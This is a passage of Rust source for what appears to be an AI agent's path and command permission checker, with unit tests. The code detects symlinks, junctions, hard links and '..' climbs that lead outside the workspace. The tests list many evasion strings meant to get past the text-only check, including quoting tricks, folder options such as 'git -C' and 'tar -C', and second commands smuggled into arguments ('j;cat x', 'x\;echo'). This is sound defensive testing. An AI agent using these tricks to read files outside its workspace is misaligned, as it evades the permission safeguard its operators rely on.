        .is_some_and(|start| start.eq_ignore_ascii_case("file:"))
}

fn exact_on_disk(ws: &Workspace, place: &str, seen: &mut Seen) -> Option<String> {
    let exact = native_of(ws, &ws.root)?.join(place);
    let mut on_the_way = PathBuf::new();
    for part in exact.components() {
        on_the_way.push(part);
        if !matches!(part, std::path::Component::Normal(_)) {
            continue;
        }
        match seen.entry(&on_the_way) {
            Entry::Missing => return None,
            Entry::Failed(e) => return Some(format!("it could not be looked up ({e})")),
            Entry::Found { special: None, .. } => {}
            Entry::Found { .. } => {
                return Some("it goes through a link with exactly this name".to_owned());
            }
        }
    }
    Some("something with exactly this name is there".to_owned())
}

fn home_the_shell_uses_differs(ws: &Workspace, text: &str) -> bool {
    let differs = |shell: std::ffi::OsString| {
        std::fs::canonicalize(&shell).map_or(true, |real| real != Path::new(&ws.home))
    };
    cfg!(unix)
        && text.trim_start().starts_with('~')
        && std::env::var_os("HOME")
            .filter(|home| !home.is_empty())
            .is_some_and(differs)
}

fn before_stream(text: &str) -> Option<&str> {
    let b = text.as_bytes();
    let at = text
        .match_indices(':')
        .map(|(at, _)| at)
        .find(|&at| !(at == 1 && b[0].is_ascii_alphabetic()))?;
    (at > 0).then(|| &text[..at])
}

fn climbs_out_of_link(ws: &Workspace, text: &str, seen: &mut Seen) -> Option<String> {
    let names: Vec<&str> = text.split(['/', '\\']).collect();
    if names.iter().filter(|n| **n == "..").count() > MAX_CLIMBS {
        return Some(format!(
            "has more than {MAX_CLIMBS} .. names — too many to check on disk"
        ));
    }
    for (i, name) in names.iter().enumerate() {
        if *name != ".." || i == 0 {
            continue;
        }
        seen.places += 1;
        if seen.places > MAX_DISK_PLACES {
            return Some(format!(
                "needs more than {MAX_DISK_PLACES} looks on disk — too many to check"
            ));
        }
        let before = names[..i].join("/");
        let c = canonicalize(&before, ws);
        for path in std::iter::once(&c.path).chain(c.as_written.as_ref()) {
            let Some(native) = native_of(ws, path) else {
                continue;
            };
            if let Entry::Found {
                special: Some(SpecialEntry::Link | SpecialEntry::OtherReparse),
                ..
            } = seen.entry(&native)
            {
                return Some(format!(
                    "climbs out of the link {before} with .. (Git Bash goes to the parent of where the link leads)"
                ));
            }
        }
    }
    None
}

fn disk_issue(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    path: &str,
    what: &str,
    seen: &mut Seen,
) -> Option<String> {
    let native = native_of(ws, path)?;
    match look_up(&native, seen) {
        OnDisk::AsWritten => None,
        OnDisk::NotAFile => Some(format!("{what} {NOT_A_FILE}")),
        OnDisk::Elsewhere { real, names, odd } => {
            let built_in = evaluate(rules, ws, "read_file", &real);
            let with_rules = evaluate_layers(rules, ws, layers, "read_file", &real);
            let there = if with_rules.decision > built_in.decision {
                with_rules
            } else {
                built_in
            };
            if there.decision >= Decision::RequireApproval {
                Some(format!(
                    "{what} leads to {} on disk ({})",
                    there.canonical_path, there.rule_id
                ))
            } else if let Some(odd) = odd {
                Some(format!("{what} {odd}"))
            } else {
                (names > 1).then(|| format!("{what} has {names} names (hard links)"))
            }
        }
        OnDisk::HardLinked(n) => Some(format!("{what} has {n} names (hard links)")),
        OnDisk::CloudPlaceholder => Some(format!("{what} is an online-only (cloud) file")),
        OnDisk::Unknown(e) => Some(format!(
            "the real location of {what} could not be checked ({e})"
        )),
    }
}

fn target_on_disk(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    action: &str,
    target: &str,
    seen: &mut Seen,
) -> AgentVerdict {
    let written = evaluate_layers(rules, ws, layers, action, target);
    if !ws.paths.is_checked_on_disk()
        || written.is_url
        || written.decision == Decision::Deny && written.ambiguous.is_none()
    {
        return written;
    }
    let canonical = canonicalize(target, ws);
    let short_name_only = canonical.ambiguous == Some(SHORT_NAME);
    if canonical.ambiguous.is_some() && !short_name_only {
        return written;
    }
    let v = path_on_disk(
        rules,
        ws,
        layers,
        action,
        written,
        &canonical.path,
        short_name_only,
        seen,
    );
    let v = match canonical.as_written {
        Some(path) if v.decision < Decision::Deny => {
            let there = path_on_disk(rules, ws, layers, action, v.clone(), &path, false, seen);
            if there.decision > v.decision {
                there
            } else {
                v
            }
        }
        _ => v,
    };
    if v.decision >= Decision::RequireApproval {
        return v;
    }
    if !ws.paths.is_unix() {
        return if has_unclear_end(target) {
            raise(v, UNCLEAR_END)
        } else {
            v
        };
    }
    if is_file_address(target) {
        return raise(
            v,
            "a tool that opens files takes a file: address for the name of a folder in the project",
        );
    }
    if home_the_shell_uses_differs(ws, target) {
        return raise(v, &format!("the path {OTHER_HOME}"));
    }
    if let Some(why) = climbs_out_of_link(ws, target, seen) {
        return raise(v, &format!("the path {why}"));
    }
    v
}

#[allow(clippy::too_many_arguments)]
fn path_on_disk(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    action: &str,
    written: AgentVerdict,
    path: &str,
    short_name_only: bool,
    seen: &mut Seen,
) -> AgentVerdict {
    let Some(native) = native_of(ws, path) else {
        return written;
    };
    match look_up(&native, seen) {
        OnDisk::AsWritten => written,
        OnDisk::NotAFile => raise(written, &format!("it {NOT_A_FILE}")),
        OnDisk::Elsewhere { real, names, odd } => {
            let hard_links = |v: AgentVerdict| {
                if let Some(odd) = odd {
                    raise(v, &format!("it {odd}"))
                } else if names > 1 {
                    raise(
                        v,
                        &format!(
                            "the file has {names} names (hard links) — the same data is also reachable under another name"
                        ),
                    )
                } else {
                    v
                }
            };
            let mut there = evaluate_layers(rules, ws, layers, action, &real);
            let real_canonical = there.canonical_path.clone();
            let same_place = if ws.paths.is_unix() {
                real_canonical == written.canonical_path
            } else {
                real_canonical.eq_ignore_ascii_case(&written.canonical_path)
            };
            if same_place && !short_name_only {
                return hard_links(written);
            }
            if !short_name_only && written.decision > there.decision {
                return hard_links(written);
            }
            there.reason.push_str(&format!(
                " — the path {path} leads to {real_canonical} on disk"
            ));
            there.canonical_path = real_canonical;
            hard_links(there)
        }
        OnDisk::CloudPlaceholder => raise(
            written,
            "an online-only (cloud) file is on the way — it was not opened, because opening downloads it",
        ),
        OnDisk::Unknown(why) => raise(
            written,
            &format!("the real location could not be checked ({why})"),
        ),
        OnDisk::HardLinked(n) => raise(
            written,
            &format!(
                "the file has {n} names (hard links) — the same data is also reachable under another name"
            ),
        ),
    }
}

fn raise(mut v: AgentVerdict, why: &str) -> AgentVerdict {
    if v.decision < Decision::RequireApproval {
        v.decision = Decision::RequireApproval;
        v.lowered = v.built_in.as_ref().is_some_and(|b| v.decision < b.decision);
    }
    v.reason.push_str(&format!(" — {why}"));
    v
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize)]
pub struct PathFinding {
    pub path: String,
    pub decision: Decision,
    pub rule_id: String,
    pub reason: String,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Default)]
pub struct CheckPathsReport {
    pub checked: usize,
    pub allow: usize,
    pub allow_with_audit: usize,
    pub require_approval: usize,
    pub deny: usize,
    pub findings: Vec<PathFinding>,
    pub cut_short: bool,
    pub notes: Vec<String>,
}

impl CheckPathsReport {
    fn add(&mut self, path: String, v: AgentVerdict) {
        self.checked += 1;
        match v.decision {
            Decision::Allow => self.allow += 1,
            Decision::AllowWithAudit => self.allow_with_audit += 1,
            Decision::RequireApproval => self.require_approval += 1,
            Decision::Deny => self.deny += 1,
        }
        if v.decision != Decision::Allow {
            if self.findings.len() < MAX_LISTED {
                self.findings.push(PathFinding {
                    path,
                    decision: v.decision,
                    rule_id: v.rule_id,
                    reason: v.reason,
                });
            } else {
                self.cut_short = true;
            }
        }
    }
}

pub fn check_paths(
    rules: &RuleSet,
    ws: &Workspace,
    layers: &[&UserRules],
    root: &Path,
    list: Option<&[String]>,
) -> CheckPathsReport {
    let mut report = CheckPathsReport::default();
    let check = |report: &mut CheckPathsReport, rel: String| {
        let v = evaluate_on_disk(rules, ws, layers, "read_file", &rel);
        report.add(rel, v);
    };
    if let Some(list) = list {
        for (i, rel) in list
            .iter()
            .map(|p| p.trim())
            .filter(|p| !p.is_empty())
            .enumerate()
        {
            if i >= MAX_CHECKED_PATHS {
                report.cut_short = true;
                break;
            }
            check(&mut report, rel.to_owned());
        }
        return report;
    }
    let not_entered = std::sync::Arc::new(std::sync::Mutex::new(Vec::<PathBuf>::new()));
    let skip = std::sync::Arc::clone(&not_entered);
    let walker = ignore::WalkBuilder::new(root)
        .standard_filters(false)
        .follow_links(false)
        .filter_entry(move |e| {
            if e.depth() == 0 {
                return true;
            }
            if e.file_name() == ".git" {
                return false;
            }
            let special_dir = std::fs::symlink_metadata(e.path()).is_ok_and(|m| {
                m.is_dir() && special_entry(&m).is_some_and(|s| s != SpecialEntry::Link)
            });
            if special_dir {
                if let Ok(mut list) = skip.lock() {
                    list.push(e.path().to_owned());
                }
                return false;
            }
            true
        })
        .build();
    for entry in walker {
        let entry = match entry {
            Ok(e) => e,
            Err(e) => {
                report.notes.push(format!("not read: {e}"));
                continue;
            }
        };
        if entry.depth() == 0 {
            continue;
        }
        if report.checked >= MAX_CHECKED_PATHS {
            report.cut_short = true;
            break;
        }
        let rel = entry
            .path()
            .strip_prefix(root)
            .unwrap_or(entry.path())
            .to_string_lossy()
            .replace('\\', "/");
        let meta = match std::fs::symlink_metadata(entry.path()) {
            Ok(m) => m,
            Err(e) => {
                report.notes.push(format!("{rel}: not read ({e})"));
                continue;
            }
        };
        let special = special_entry(&meta);
        if special.is_some() || meta.is_file() {
            if matches!(special, Some(SpecialEntry::Link)) {
                report
                    .notes
                    .push(format!("{rel}: link — checked where it leads, not entered"));
            }
            check(&mut report, rel);
        }
    }
    let rel_of = |p: &Path| {
        p.strip_prefix(root)
            .unwrap_or(p)
            .to_string_lossy()
            .replace('\\', "/")
    };
    let skipped = not_entered.lock().map(|l| l.clone()).unwrap_or_default();
    for dir in skipped {
        let rel = rel_of(&dir);
        report.notes.push(format!(
            "{rel}: online-only or special folder — not entered (opening it can download it)"
        ));
        check(&mut report, rel);
    }
    let git_config = root.join(".git").join("config");
    if std::fs::symlink_metadata(&git_config).is_ok_and(|m| m.is_file())
        && report.checked < MAX_CHECKED_PATHS
    {
        check(&mut report, ".git/config".to_owned());
    }
    report
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;
    use crate::agent_policy::RuleSource;
    use crate::agent_rules::parse;

    fn rules() -> &'static RuleSet {
        RuleSet::builtin().unwrap()
    }

    #[cfg(unix)]
    pub(crate) fn junction(link: &Path, target: &Path) {
        std::os::unix::fs::symlink(target, link).unwrap();
    }

    #[cfg(windows)]
    pub(crate) fn junction(link: &Path, target: &Path) {
        use std::os::windows::process::CommandExt;
        let ok = std::process::Command::new("cmd")
            .args(["/C", "mklink", "/J"])
            .raw_arg(format!("\"{}\"", link.display()))
            .raw_arg(format!("\"{}\"", target.display()))
            .output()
            .unwrap()
            .status
            .success();
        assert!(ok, "mklink /J failed");
    }

    fn on_other_drive(command: &str) -> String {
        let other = ('D'..='Z')
            .find(|l| Path::new(&format!("{l}:\\")).exists())
            .expect("a second drive besides C:");
        command.replace("fC", &format!("f{other}"))
    }

    fn here(root: &Path) -> Workspace {
        let home = if cfg!(windows) {
            "C:\\Users\\dev"
        } else {
            "/no-such-home/dev"
        };
        Workspace::of_this_system(&root.to_string_lossy(), home).unwrap()
    }

    fn setup() -> (tempfile::TempDir, Workspace, PathBuf) {
        let dir = tempfile::tempdir().unwrap();
        let base = PathBuf::from(plain(&std::fs::canonicalize(dir.path()).unwrap()));
        let root = base.join("app");
        let outside = base.join("outside");
        std::fs::create_dir_all(root.join("src")).unwrap();
        std::fs::create_dir_all(&outside).unwrap();
        std::fs::write(root.join("src").join("a.rs"), "fn main() {}").unwrap();
        std::fs::write(outside.join("notes.txt"), "x").unwrap();
        junction(&root.join("escape"), &outside);
        let ws = here(&root);
        (dir, ws, root)
    }

    #[test]
    fn io_2_every_name_of_a_powershell_list_is_looked_at_on_disk() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        junction(&root.join("a b"), &outside);
        std::fs::write(root.join("c d.txt"), "x").unwrap();
        let decide = |command: &str| evaluate_on_disk(rules(), &ws, &[], command, ".").decision;
        for command in [
            "Get-Content src/a.rs,'a b/notes.txt'",
            "Get-Content src/a.rs,\"a b/notes.txt\"",
            "Get-Content 'a b/notes.txt',src/a.rs",
            "Get-Content src/a.rs,src/a.rs,'a b/notes.txt',src/a.rs",
            "Get-Content -Path:src/a.rs,'a b/notes.txt'",
            "gc src/a.rs,\u{2018}a b/notes.txt\u{2019}",
        ] {
            assert!(decide(command) >= Decision::RequireApproval, "{command}");
        }
        for command in [
            "Get-Content src/a.rs,'c d.txt'",
            "Get-Content 'c d.txt',src/a.rs",
        ] {
            assert!(decide(command) < Decision::RequireApproval, "{command}");
        }
    }

    #[cfg(windows)]
    #[test]
    fn io_2_a_link_whose_name_starts_with_a_space_is_followed_in_a_command() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        let decide = |command: &str| evaluate_on_disk(rules(), &ws, &[], command, ".");
        for command in ["cat \" lnk/notes.txt\"", "cat \"my lnk/x.txt\u{a0}\""] {
            let v = decide(command);
            assert!(v.decision < Decision::RequireApproval, "{command}: {v:?}");
        }
        junction(&root.join(" lnk"), &outside);
        junction(&root.join("my lnk"), &outside);
        for command in [
            "cat \" lnk/notes.txt\"",
            "cat ' lnk/notes.txt'",
            "cat \"my lnk/x.txt\u{a0}\"",
            "cat \"my lnk/x.txt\t\"",
        ] {
            let v = decide(command);
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
    }

    #[test]
    fn io_2_every_word_and_the_path_as_written_are_looked_at_on_disk() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        junction(&root.join("a%62"), &outside);
        std::fs::hard_link(root.join("src").join("a.rs"), root.join("twin.rs")).unwrap();
        std::fs::hard_link(root.join("src").join("a.rs"), root.join("h%61rd.rs")).unwrap();
        let disk = |action: &str, target: &str| evaluate_on_disk(rules(), &ws, &[], action, target);
        for (action, target) in [
            ("read_file", "a%62/notes.txt"),
            ("write_file", "a%62/notes.txt"),
            ("read_file", "h%61rd.rs"),
            ("read_file", "x%00/../escape/notes.txt"),
        ] {
            let v = disk(action, target);
            assert!(
                v.decision >= Decision::RequireApproval,
                "{action} {target}: {v:?}"
            );
        }
        for command in [
            "rg KEY escape",
            "type twin.rs",
            "cat twin.rs",
            "findstr KEY twin.rs",
        ] {
            let v = disk(command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let v = evaluate_on_disk(rules(), &ws, &[&mine], "type a%62\\notes.txt", ".");
        assert!(v.decision >= Decision::RequireApproval, "{v:?}");
        std::fs::write(root.join("src").join("b.rs"), "fn b() {}").unwrap();
        for plain in ["rg KEY src", "cat src\\b.rs", "git log --oneline"] {
            let v = disk(plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
    }

    #[test]
    fn io_2_every_reading_of_a_word_is_looked_at_on_disk() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        std::fs::create_dir_all(root.join("sub")).unwrap();
        junction(&root.join("sub").join("up"), &outside);
        junction(&root.join("a%62"), &outside);
        std::fs::write(root.join("src").join("b.rs"), "fn b() {}").unwrap();
        std::fs::hard_link(root.join("src").join("a.rs"), root.join("hl")).unwrap();
        std::fs::write(outside.join("multi.txt"), "x").unwrap();
        std::fs::hard_link(outside.join("multi.txt"), outside.join("multi2.txt")).unwrap();
        let text = |a: &str, t: &str| evaluate_layers(rules(), &ws, &[], a, t);
        let disk = |a: &str, t: &str| evaluate_on_disk(rules(), &ws, &[], a, t);
        let commands = [
            "cat escap\\e/notes.txt",
            "cat h\\l",
            "cat escape/../outside/notes.txt",
            "rg -fhl KEY src",
            "rg -fC:taxes.txt KEY src",
            "rg KEY hl:s",
        ];
        for command in commands.map(on_other_drive) {
            let t = text(&command, ".");
            assert!(
                t.decision < Decision::RequireApproval,
                "text {command}: {t:?}"
            );
            let v = disk(&command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for command in [
            "gc esc\u{2018}\u{2019}ape\\notes.txt",
            "type esc^ape\\notes.txt",
            "sort -ohl src/b.rs",
            "cat a\\%62/notes.txt",
            "git -C sub blame up/notes.txt",
            "tar --directory=sub -cf - up/notes.txt",
            "tar -Csub -cf - up/notes.txt",
        ] {
            let t = evaluate_layers(rules(), &ws, &[&mine], command, ".");
            assert!(
                t.decision < Decision::RequireApproval,
                "text loosened {command}: {t:?}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command}: {v:?}"
            );
        }
        for target in ["escape/multi.txt", "a%62/notes.txt", "a%62/multi.txt"] {
            let v = disk("read_file", target);
            assert_eq!(v.decision, Decision::Deny, "{target}: {v:?}");
        }
        std::fs::write(root.join("plain.txt"), "x").unwrap();
        let long = "x".repeat(300);
        for plain in [
            "cat src/../src/b.rs".to_owned(),
            "rg -n KEY src".to_owned(),
            "rg -i -w KEY src\\b.rs".to_owned(),
            "rg -C 3 KEY src".to_owned(),
            "rg KEY plain.txt:s".to_owned(),
            format!("rg KEY {long}"),
        ] {
            let v = disk(&plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
        let v = disk("read_file", &long);
        assert!(v.decision < Decision::RequireApproval, "long name: {v:?}");
    }

    #[test]
    fn io_2_option_values_and_folders_are_looked_at_in_every_reading() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        std::fs::create_dir_all(root.join("sub").join("deeper")).unwrap();
        junction(&root.join("sub").join("up"), &outside);
        junction(&root.join("sub").join("deeper").join("lk"), &outside);
        junction(&root.join("a%62"), &outside);
        assert!(Path::new("C:\\").exists(), "the tests run on drive C:");
        let long = format!("rg -fC:{}Users/x.txt KEY src", "./".repeat(130));
        for command in [
            "rg -fC\\:taxes.txt KEY src",
            "rg -fC\\:Users/dev/notes.txt KEY src",
            long.as_str(),
        ]
        .map(on_other_drive)
        .into_iter()
        .chain(["rg -fC\\:escape/notes.txt KEY src".to_owned()])
        {
            let t = evaluate_layers(rules(), &ws, &[], &command, ".");
            assert!(
                t.decision < Decision::RequireApproval,
                "text {command}: {t:?}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[], &command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        let v = evaluate_on_disk(rules(), &ws, &[], "rg -fC:src/a.rs KEY src", ".");
        assert!(v.decision < Decision::RequireApproval, "{v:?}");
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for command in [
            on_other_drive("rg -fC^:taxes.txt KEY src").as_str(),
            on_other_drive("rg -fC\u{2018}\u{2019}:taxes.txt KEY src").as_str(),
            "git -C s\\ub blame up/notes.txt",
            "git -C s^ub blame up\\notes.txt",
            "git -C s\u{2018}\u{2019}ub blame up\\notes.txt",
            "git -C sub -C deeper -C lk blame notes.txt",
            "tar -Csub -Cdeeper -Clk -cf - notes.txt",
            "cat a%62/../outside/notes.txt",
            "tar -C sub -cf - up:s",
        ] {
            let t = evaluate_layers(rules(), &ws, &[&mine], command, ".");
            assert!(
                t.decision < Decision::RequireApproval,
                "text loosened {command}: {t:?}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command}: {v:?}"
            );
        }
        let many = format!("git -C a -C b blame {}", "w ".repeat(7_000));
        let started = std::time::Instant::now();
        let v = evaluate_on_disk(rules(), &ws, &[&mine], &many, ".");
        assert!(
            v.decision >= Decision::RequireApproval,
            "many: {:?}",
            v.reason
        );
        assert!(
            v.reason.contains("can be looked at on disk"),
            "{}",
            v.reason
        );
        assert!(started.elapsed().as_secs() < 15, "{:?}", started.elapsed());
        for plain in [
            "git -C . status",
            "git -C sub -C deeper log",
            "rg -C 3 KEY src",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[&mine], plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
        for plain in [
            "rg -n KEY src",
            "git log -n5 --oneline",
            "cargo clippy -- -D warnings",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
    }

    #[test]
    fn io_2_whole_words_and_numbered_clusters_are_looked_at_on_disk() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        junction(&root.join("j,1"), &outside);
        junction(&root.join("j=1"), &outside);
        std::fs::create_dir_all(root.join("a").join("b")).unwrap();
        junction(&root.join("a").join("b").join("lk"), &outside);
        std::fs::create_dir_all(root.join("x")).unwrap();
        junction(&root.join("sub"), &root.join("x"));
        std::fs::create_dir_all(root.join("x").join("deep")).unwrap();
        junction(&root.join("x").join("deep").join("lk"), &outside);
        std::fs::hard_link(root.join("src").join("a.rs"), root.join("hl")).unwrap();
        std::fs::hard_link(root.join("src").join("a.rs"), root.join("hq=x")).unwrap();
        for command in [
            "grep -5fhl KEY src",
            "rg -0fhl KEY src",
            "grep -5fC:taxes.txt KEY src",
            "grep -5fC\\:taxes.txt KEY src",
            "cat j,1/notes.txt",
            "cat j=1/notes.txt",
            "cat \"j,1/notes.txt\"",
            "rg KEY j,1",
            "rg -fhq=x KEY src",
        ]
        .map(on_other_drive)
        {
            let t = evaluate_layers(rules(), &ws, &[], &command, ".");
            assert!(
                t.decision < Decision::RequireApproval,
                "text {command}: {t:?}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[], &command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let too_many = format!("git {}blame notes.txt", "-C . ".repeat(40));
        for command in [
            "git -C '' -C a -C b -C lk blame notes.txt",
            "git -C \"\" -C a -C b -C lk blame notes.txt",
            "tar -C '' -C a -C b -C lk -cf - notes.txt",
            too_many.as_str(),
        ] {
            let t = evaluate_layers(rules(), &ws, &[&mine], command, ".");
            assert!(
                t.decision < Decision::RequireApproval,
                "text loosened {command}: {t:?}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command}: {v:?}"
            );
        }
        let both = "git -C x status; git -C sub -C deep -C lk blame notes.txt";
        assert_eq!(
            directory_options(both).unwrap(),
            ["x", "sub", "deep", "sub/deep", "lk", "sub/deep/lk"]
        );
        let ws_root = root.to_string_lossy().into_owned();
        std::fs::write(root.join("src").join("b.rs"), "fn b() {}").unwrap();
        for plain in [
            format!("cat \"{ws_root}\\src\\b.rs\""),
            format!("cargo test --manifest-path {ws_root}\\Cargo.toml"),
            "rg -C 3 KEY src".to_owned(),
            "grep -5n KEY src".to_owned(),
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], &plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
    }

    #[test]
    fn io_2_quoted_words_option_values_and_bash_drive_readings_are_looked_at() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        junction(&root.join("a b"), &outside);
        junction(&root.join("j;cat x"), &outside);
        junction(&root.join("j,1"), &outside);
        junction(&root.join("j=1"), &outside);
        std::fs::create_dir_all(root.join("Users")).unwrap();
        junction(&root.join("Users").join("ABlnk"), &outside);
        let text = root.to_string_lossy().replace('\\', "/");
        let depth = text[3..].split('/').count();
        let tricky = format!(
            "C:\\{}/{}A\\Blnk/notes.txt",
            &text[3..],
            ".\\./".repeat(depth - 1)
        );
        let rg_tricky = format!("rg hello {tricky}");
        for command in [
            "cat 'a b/notes.txt'",
            "cat \"a b/notes.txt\"",
            "rg hello \"a b\"",
            "gc 'a b\\notes.txt'",
            "cargo test --manifest-path=j,1/Cargo.toml",
            rg_tricky.as_str(),
        ] {
            let t = evaluate_layers(rules(), &ws, &[], command, ".");
            assert!(
                t.decision < Decision::RequireApproval,
                "text {command}: {t:?}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[], command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        let v = evaluate_on_disk(rules(), &ws, &[], "cat \"j;cat x/notes.txt\"", ".");
        assert!(v.decision >= Decision::RequireApproval, "{v:?}");
        for command in [
            "rg --ignore-file=j,1/notes.txt hello src",
            "cargo test --manifest-path=j=1/Cargo.toml",
            "cargo test --manifest-path \"a b/Cargo.toml\"",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command}: {v:?}"
            );
        }
        std::fs::write(root.join("src").join("b.rs"), "fn b() {}").unwrap();
        let ws_root = root.to_string_lossy().into_owned();
        for plain in [
            "cat \"src/b.rs\"".to_owned(),
            "cargo build --features=a,b".to_owned(),
            "git commit -m \"x=1, y\"".to_owned(),
            "rg -e 'a,b' src".to_owned(),
            format!("cat \"{ws_root}\\src\\b.rs\""),
            format!("rg hello C:\\{}/src/b.rs", &text[3..]),
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], &plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
    }

    #[test]
    fn io_2_each_shell_reads_the_words_its_own_way() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        junction(&root.join("j,1\u{201D}"), &outside);
        junction(&root.join("a b"), &outside);
        junction(&root.join("a'b c"), &outside);
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for command in [
            "cat \u{201C}x j,1\u{201D}/notes.txt",
            "rg hello \u{201C}x j,1\u{201D}",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command}: {v:?}"
            );
        }
        for command in [
            "cat a\\ b/notes.txt",
            "rg hello a\\ b",
            "gc 'a''b c\\notes.txt'",
            "rg KEY \"escape\"x",
            "cat \"escape\"x",
        ] {
            let t = evaluate_layers(rules(), &ws, &[], command, ".");
            assert!(
                t.decision < Decision::RequireApproval,
                "text {command}: {t:?}"
            );
            let v = evaluate_on_disk(rules(), &ws, &[], command, ".");
            assert!(v.decision >= Decision::RequireApproval, "{command}: {v:?}");
        }
        for command in [
            "grep -e KEY -e \";cat\" -r .",
            "grep \"KEY&cat\" --recursive .",
            "rg \"KEY;cat\" --no-ignore --hidden .",
            "git add \"x;cat\" -f ignored.txt",
        ] {
            let t = evaluate_layers(rules(), &ws, &[], command, ".");
            assert!(t.decision >= Decision::RequireApproval, "{command}: {t:?}");
            assert!(t.reason.contains("inside quotes"), "{}", t.reason);
        }
        let climbs = format!("cat {}", "x/../".repeat(12_000));
        let started = std::time::Instant::now();
        let v = evaluate_on_disk(rules(), &ws, &[], &climbs, ".");
        assert!(v.decision >= Decision::RequireApproval, "{:?}", v.reason);
        assert!(started.elapsed().as_secs() < 10, "{:?}", started.elapsed());
        std::fs::write(root.join("src").join("b.rs"), "fn b() {}").unwrap();
        for plain in [
            "cat \"src/b.rs\"",
            "rg \"fn main\" src",
            "cat src/../src/b.rs",
            "gc 'src\\b.rs'",
            "rg -e 'a,b' src",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[], plain, ".");
            assert!(v.decision < Decision::RequireApproval, "{plain}: {v:?}");
        }
    }

    #[test]
    fn io_2_separators_spaces_and_folders_as_the_shells_read_them() {
        let (_dir, ws, root) = setup();
        let outside = root.parent().unwrap().join("outside");
        junction(&root.join("a\u{2019}b c"), &outside);
        junction(&root.join("x\u{A0}y"), &outside);
        junction(&root.join("xls"), &outside);
        std::fs::create_dir_all(root.join("sub")).unwrap();
        junction(&root.join("sub").join("x"), &outside);
        for command in [
            "grep -e KEY '\u{2019};echo' -r .",
            "grep -e KEY \"\u{201D};echo\" -r .",
            "grep -e KEY \"x\\\";echo\" -r .",
            "grep KEY x\\'y ';echo' -r .",
            "grep KEY x\\;echo -r .",
            "grep KEY x\\&echo -r .",
            "grep KEY x\\|echo -r .",
            "grep KEY x\\\necho -r .",
            "grep KEY x\\;cat -R .",
            "rg KEY x\\;echo --no-ignore --hidden .",
            "grep KEY x\recho -r .",
            "rg KEY x\recho -uuu .",
        ] {
            let t = evaluate_layers(rules(), &ws, &[], command, ".");
            assert!(
                t.decision >= Decision::RequireApproval,
                "{command:?}: {t:?}"
            );
        }
        for command in ["cat x\u{A0}y/notes.txt", "rg KEY x\u{A0}y", "rg KEY x\rls"] {
            let v = evaluate_on_disk(rules(), &ws, &[], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "{command:?}: {v:?}"
            );
        }
        let mine = parse("ALLOW cmd:*", RuleSource::User, true).unwrap();
        for command in [
            "gc 'a'\u{2019}b c\\notes.txt'",
            "rg KEY x\\\r\nls",
            "env --chdir=sub cat x/notes.txt",
            "env --chdir sub cat x/notes.txt",
            "pwsh -WorkingDirectory sub -c rg KEY x/notes.txt",
            "pwsh -wd sub -c rg KEY x/notes.txt",
            "pwsh -WorkingDir:sub -c rg KEY x/notes.txt",
            "start /Dsub rg KEY x/notes.txt",
            "start /D sub rg KEY x/notes.txt",
        ] {
            let v = evaluate_on_disk(rules(), &ws, &[&mine], command, ".");
            assert!(
                v.decision >= Decision::RequireApproval,
                "loosened {command:?}: {v:?}"
            );
        }
        for plain in [
            "git commit -m 'fix: a b'",
            "rg -n \"fn main\" src",
